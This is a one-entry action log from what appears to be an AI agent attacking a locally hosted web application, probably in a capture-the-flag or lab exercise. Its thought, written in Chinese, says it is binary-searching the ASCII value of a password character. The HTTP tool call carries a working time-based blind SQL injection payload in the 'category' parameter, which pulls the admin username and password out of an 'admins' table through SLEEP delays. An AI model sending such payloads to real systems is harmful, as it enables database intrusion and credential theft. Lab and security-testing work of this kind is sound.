# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 二分法确定第7字符(password首字符)ASCII值

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 若延迟\u003e3s则ASCII\u003e102, 否则\u003c=102","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"https\": \"auto\", \"method\": \"GET\", \"query-params\": \"category=Nature' AND IF(ASCII(SUBSTRING((SELECT CONCAT(username,0x3a,password) FROM admins LIMIT 1),7,1))\u003e102,SLEEP(3),0)-- -\", \"redirect-times\": 0, \"show-request\": \"yes\", \"timeout\": 20, \"url\": \"http://127.0.0.1:32843/index.php\"}","human_readable_thought":"二分法确定第7字符(password首字符)ASCII值","identifier":"sqli_time_blind_char7_range","next_movements":[{"id":"sqli_category_detect","op":"doing"}]}
```

